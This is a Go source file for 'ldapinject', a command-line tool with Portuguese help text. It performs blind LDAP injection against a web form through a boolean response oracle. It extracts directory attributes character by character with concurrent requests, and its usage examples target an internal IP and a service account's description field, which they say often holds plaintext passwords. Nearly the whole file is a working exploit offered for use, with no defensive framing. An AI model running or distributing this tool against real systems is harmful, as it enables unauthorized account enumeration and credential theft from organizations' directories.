package main

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/signal"
	"regexp"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const version = "1.0"

type stringList []string

func (s *stringList) String() string     { return strings.Join(*s, ",") }
func (s *stringList) Set(v string) error { *s = append(*s, v); return nil }

var (
	flURL     = flag.String("u", "", "URL alvo (obrigatório)")
	flMethod  = flag.String("X", "POST", "método HTTP")
	flData    = flag.String("d", "", "corpo da requisição contendo o marcador LDAPI")
	flHeaders stringList
	flTmpl    = flag.String("tmpl", "*)(&CLAUSES", "template de injeção; CLAUSES é substituído pelas cláusulas geradas")
	flEnc     = flag.String("enc", "json", "codificação do payload no corpo: json|url|raw")
	flTrue    = flag.String("mr", "", "regex no corpo da resposta que significa VERDADEIRO (obrigatório)")
	flFalse   = flag.String("fr", "", "regex no corpo que significa FALSO (opcional; valida cada resposta)")
	flAttr    = flag.String("attr", "sAMAccountName", "atributo LDAP a extrair")
	flAttrs   stringList
	flCharset = flag.String("charset", "abcdefghijklmnopqrstuvwxyz0123456789.-_@$ ", "alfabeto testado por posição")
	flMaxLen  = flag.Int("maxlen", 64, "comprimento máximo de um valor")
	flMaxVals = flag.Int("max", 100, "máximo de valores distintos por atributo")
	flPrefix  = flag.String("prefix", "", "começa a busca a partir deste prefixo")
	flWhere   = flag.String("where", "", "cláusula extra que restringe as entradas (ex.: (sAMAccountName=svc_mlflow))")
	flConc    = flag.Int("c", 20, "requisições concorrentes")
	flTimeout = flag.Duration("timeout", 15*time.Second, "timeout por requisição")
	flRetries = flag.Int("retries", 2, "novas tentativas por requisição com erro de rede")
	flTest    = flag.String("test", "", "envia um único payload literal e imprime o veredito do oráculo")
	flCalib   = flag.Bool("calib", true, "calibra o template com uma cláusula sempre-verdadeira e outra sempre-falsa")
	flJSON    = flag.Bool("json", false, "emite eventos NDJSON em stdout")
	flVerbose = flag.Bool("v", false, "progresso em stderr")
	flQPS     = flag.Int("rate", 0, "teto de requisições por segundo (0 = sem teto)")
)

func usage() {
	w := flag.CommandLine.Output()
	fmt.Fprintf(w, "ldapinject %s — extrai atributos por LDAP injection cega usando um oráculo booleano\n\n", version)
	fmt.Fprintf(w, "USO\n  ldapinject -u <url> -d '<corpo com LDAPI>' -mr '<regex de verdadeiro>' [opções]\n\n")
	fmt.Fprintf(w, "COMO FUNCIONA\n")
	fmt.Fprintf(w, "  O alvo concatena a entrada dentro de um filtro, tipicamente\n")
	fmt.Fprintf(w, "      (&(objectClass=user)(mail=ENTRADA))\n")
	fmt.Fprintf(w, "  O template padrão -tmpl '*)(&CLAUSES' fecha (mail=, abre um (& e deixa\n")
	fmt.Fprintf(w, "  os parênteses finais do próprio alvo fecharem o que foi aberto. Ajuste\n")
	fmt.Fprintf(w, "  -tmpl se o filtro do alvo tiver outra quantidade de parênteses.\n\n")
	fmt.Fprintf(w, "OPÇÕES\n")
	flag.PrintDefaults()
	fmt.Fprintf(w, "\nEXEMPLOS\n")
	fmt.Fprintf(w, "  # lista os sAMAccountName de todos os usuários que o filtro alcança\n")
	fmt.Fprintf(w, "  ldapinject -u http://172.20.1.64:8080/api/v1/contact/submit \\\n")
	fmt.Fprintf(w, "      -d '{\"email\":\"LDAPI\",\"message\":\"x\"}' -H 'Content-Type: application/json' \\\n")
	fmt.Fprintf(w, "      -mr '\"userFound\":true' -attr sAMAccountName\n\n")
	fmt.Fprintf(w, "  # lê a description de um usuário específico (senha em texto claro é clássico)\n")
	fmt.Fprintf(w, "  ldapinject -u http://172.20.1.64:8080/api/v1/contact/submit \\\n")
	fmt.Fprintf(w, "      -d '{\"email\":\"LDAPI\",\"message\":\"x\"}' -H 'Content-Type: application/json' \\\n")
	fmt.Fprintf(w, "      -mr '\"userFound\":true' -attr description \\\n")
	fmt.Fprintf(w, "      -where '(sAMAccountName=svc_mlflow)' -charset 'abc...XYZ0123456789!@#$%%'\n")
}

func fail(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "erro: "+format+"\n", a...)
	usage()
	os.Exit(2)
}

type oracle struct {
	client  *http.Client
	hdrs    []string
	reTrue  *regexp.Regexp
	reFalse *regexp.Regexp
	sem     chan struct{}
	ticker  <-chan time.Time
	reqs    int64
	errs    int64
	ctx     context.Context
}

func newOracle(ctx context.Context) *oracle {
	tr := &http.Transport{
		Proxy:               http.ProxyFromEnvironment,
		MaxIdleConns:        512,
		MaxIdleConnsPerHost: 512,
		MaxConnsPerHost:     0,
		IdleConnTimeout:     90 * time.Second,
		DisableCompression:  true,
	}
	o := &oracle{
		client: &http.Client{Transport: tr, Timeout: *flTimeout,
			CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }},
		hdrs:   flHeaders,
		reTrue: regexp.MustCompile(*flTrue),
		sem:    make(chan struct{}, *flConc),
		ctx:    ctx,
	}
	if *flFalse != "" {
		o.reFalse = regexp.MustCompile(*flFalse)
	}
	if *flQPS > 0 {
		o.ticker = time.Tick(time.Second / time.Duration(*flQPS))
	}
	return o
}

func encodePayload(p string) string {
	switch *flEnc {
	case "json":
		b, _ := json.Marshal(p)
		return string(b[1 : len(b)-1])
	case "url":
		var sb strings.Builder
		for i := 0; i < len(p); i++ {
			c := p[i]
			if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.' || c == '~' {
				sb.WriteByte(c)
			} else {
				fmt.Fprintf(&sb, "%%%02X", c)
			}
		}
		return sb.String()
	default:
		return p
	}
}

func (o *oracle) ask(payload string) (bool, error) {
	if o.ticker != nil {
		<-o.ticker
	}
	o.sem <- struct{}{}
	defer func() { <-o.sem }()

	body := strings.ReplaceAll(*flData, "LDAPI", encodePayload(payload))
	url := strings.ReplaceAll(*flURL, "LDAPI", encodePayload(payload))

	var lastErr error
	for try := 0; try <= *flRetries; try++ {
		if o.ctx.Err() != nil {
			return false, o.ctx.Err()
		}
		req, err := http.NewRequestWithContext(o.ctx, *flMethod, url, strings.NewReader(body))
		if err != nil {
			return false, err
		}
		for _, h := range o.hdrs {
			if k, v, ok := strings.Cut(h, ":"); ok {
				req.Header.Set(strings.TrimSpace(k), strings.TrimSpace(v))
			}
		}
		atomic.AddInt64(&o.reqs, 1)
		resp, err := o.client.Do(req)
		if err != nil {
			lastErr = err
			atomic.AddInt64(&o.errs, 1)
			time.Sleep(time.Duration(150*(try+1)) * time.Millisecond)
			continue
		}
		buf, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		if o.reTrue.Match(buf) {
			return true, nil
		}
		if o.reFalse != nil && !o.reFalse.Match(buf) {
			lastErr = fmt.Errorf("resposta não casa nem -mr nem -fr: %s", firstLine(buf))
			atomic.AddInt64(&o.errs, 1)
			continue
		}
		return false, nil
	}
	return false, lastErr
}

func firstLine(b []byte) string {
	if i := bytes.IndexByte(b, '\n'); i >= 0 {
		b = b[:i]
	}
	if len(b) > 200 {
		b = b[:200]
	}
	return string(b)
}

func escapeValue(s string) string {
	var sb strings.Builder
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case '*':
			sb.WriteString(`\2a`)
		case '(':
			sb.WriteString(`\28`)
		case ')':
			sb.WriteString(`\29`)
		case '\\':
			sb.WriteString(`\5c`)
		case 0:
			sb.WriteString(`\00`)
		default:
			sb.WriteByte(s[i])
		}
	}
	return sb.String()
}

func build(clauses string) string {
	if *flWhere != "" {
		clauses = *flWhere + clauses
	}
	return strings.ReplaceAll(*flTmpl, "CLAUSES", clauses)
}

func (o *oracle) match(attr, value string, wildcard bool) (bool, error) {
	v := escapeValue(value)
	if wildcard {
		v += "*"
	}
	return o.ask(build(fmt.Sprintf("(%s=%s)", attr, v)))
}

type result struct {
	Attr  string `json:"attr"`
	Value string `json:"value"`
}

type extractor struct {
	o       *oracle
	attr    string
	mu      sync.Mutex
	found   []string
	seen    map[string]bool
	stopped bool
	out     *bufio.Writer
}

func (e *extractor) emit(v string) {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.seen[v] {
		return
	}
	e.seen[v] = true
	e.found = append(e.found, v)
	if *flJSON {
		b, _ := json.Marshal(map[string]any{"kind": "entry", "tool": "ldapinject", "attr": e.attr, "value": v})
		fmt.Fprintln(e.out, string(b))
	} else {
		fmt.Fprintf(e.out, "%s: %s\n", e.attr, v)
	}
	e.out.Flush()
	if len(e.found) >= *flMaxVals {
		e.stopped = true
	}
}

func (e *extractor) done() bool {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.stopped
}

func (e *extractor) walk(prefix string, depth int) {
	if e.done() || depth > *flMaxLen {
		return
	}
	if prefix != "" {
		if ok, err := e.o.match(e.attr, prefix, false); err == nil && ok {
			e.emit(prefix)
		}
	}
	cs := []rune(*flCharset)
	if strings.TrimLeft(prefix, " ") == "" {
		filtered := cs[:0:0]
		for _, c := range cs {
			if c != ' ' {
				filtered = append(filtered, c)
			}
		}
		cs = filtered
	}
	type hit struct {
		c  rune
		ok bool
	}
	hits := make([]hit, len(cs))
	var wg sync.WaitGroup
	for i, c := range cs {
		wg.Add(1)
		go func(i int, c rune) {
			defer wg.Done()
			ok, err := e.o.match(e.attr, prefix+string(c), true)
			if err != nil {
				if *flVerbose {
					fmt.Fprintf(os.Stderr, "[!] %q: %v\n", prefix+string(c), err)
				}
				return
			}
			hits[i] = hit{c, ok}
		}(i, c)
	}
	wg.Wait()
	for _, h := range hits {
		if h.ok {
			if *flVerbose {
				fmt.Fprintf(os.Stderr, "[*] prefixo %q\n", prefix+string(h.c))
			}
			e.walk(prefix+string(h.c), depth+1)
		}
	}
}

func emitJSON(out *bufio.Writer, obj map[string]any) {
	b, _ := json.Marshal(obj)
	fmt.Fprintln(out, string(b))
	out.Flush()
}

func emitEnd(out *bufio.Writer, start time.Time, ok bool, count int, errMsg string) {
	if !*flJSON {
		return
	}
	e := map[string]any{"kind": "end", "tool": "ldapinject", "ok": ok,
		"count": count, "dur_ms": time.Since(start).Milliseconds()}
	if errMsg != "" {
		e["err"] = errMsg
	}
	emitJSON(out, e)
}

func main() {
	flag.Var(&flHeaders, "H", "header extra \"K: V\"; repetível")
	flag.Var(&flAttrs, "attrs", "atributo adicional a extrair; repetível (soma-se a -attr)")
	flag.Usage = usage
	flag.Parse()

	if *flURL == "" {
		fail("-u é obrigatório")
	}
	if *flTest == "" && *flTrue == "" {
		fail("-mr é obrigatório (regex que identifica a resposta VERDADEIRA)")
	}
	if *flData != "" && !strings.Contains(*flData, "LDAPI") && !strings.Contains(*flURL, "LDAPI") {
		fail("nem -d nem -u contêm o marcador LDAPI")
	}
	if *flTrue != "" {
		if _, err := regexp.Compile(*flTrue); err != nil {
			fail("-mr inválido: %v", err)
		}
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	o := newOracle(ctx)
	out := bufio.NewWriter(os.Stdout)
	defer out.Flush()
	start := time.Now()

	if *flTest != "" {
		ok, err := o.ask(*flTest)
		if err != nil {
			fmt.Fprintf(os.Stderr, "erro: %v\n", err)
			os.Exit(1)
		}
		fmt.Fprintf(out, "%v\t%s\n", ok, *flTest)
		out.Flush()
		return
	}

	if *flJSON {
		emitJSON(out, map[string]any{"kind": "begin", "tool": "ldapinject", "v": 1,
			"argv": os.Args[1:], "start": start.UTC().Format(time.RFC3339)})
	}

	if *flCalib {
		t, errT := o.ask(build("(objectClass=*)"))
		f, errF := o.ask(build("(objectClass=ldapinjectNaoExiste)"))
		if errT != nil || errF != nil {
			fmt.Fprintf(os.Stderr, "calibração falhou: %v %v\n", errT, errF)
			emitEnd(out, start, false, 0, "calibração falhou")
			os.Exit(1)
		}
		if !t || f {
			fmt.Fprintf(os.Stderr, "calibração falhou: sempre-verdadeiro=%v sempre-falso=%v\n", t, f)
			fmt.Fprintf(os.Stderr, "ajuste -tmpl (parênteses do filtro do alvo) ou -mr\n")
			emitEnd(out, start, false, 0, "calibração falhou")
			os.Exit(1)
		}
		if *flVerbose {
			fmt.Fprintf(os.Stderr, "[+] calibração ok com -tmpl %q\n", *flTmpl)
		}
	}

	attrs := append([]string{*flAttr}, flAttrs...)
	total := 0
	for _, a := range attrs {
		if ctx.Err() != nil {
			break
		}
		if *flVerbose {
			fmt.Fprintf(os.Stderr, "[*] extraindo %s\n", a)
		}
		if ok, err := o.match(a, "", true); err == nil && !ok {
			fmt.Fprintf(os.Stderr, "[-] %s: nenhuma entrada possui este atributo\n", a)
			continue
		}
		e := &extractor{o: o, attr: a, seen: map[string]bool{}, out: out}
		e.walk(*flPrefix, 0)
		sort.Strings(e.found)
		total += len(e.found)
		if e.stopped {
			fmt.Fprintf(os.Stderr, "[!] %s: parou em -max=%d valores; pode haver mais\n", a, *flMaxVals)
		}
	}
	fmt.Fprintf(os.Stderr, "\nldapinject: %d valor(es) em %s — %d requisições, %d erro(s)\n",
		total, time.Since(start).Round(time.Millisecond), atomic.LoadInt64(&o.reqs), atomic.LoadInt64(&o.errs))

	errMsg := ""
	if ctx.Err() != nil {
		errMsg = "interrompido por sinal"
	}
	emitEnd(out, start, ctx.Err() == nil, total, errMsg)
}
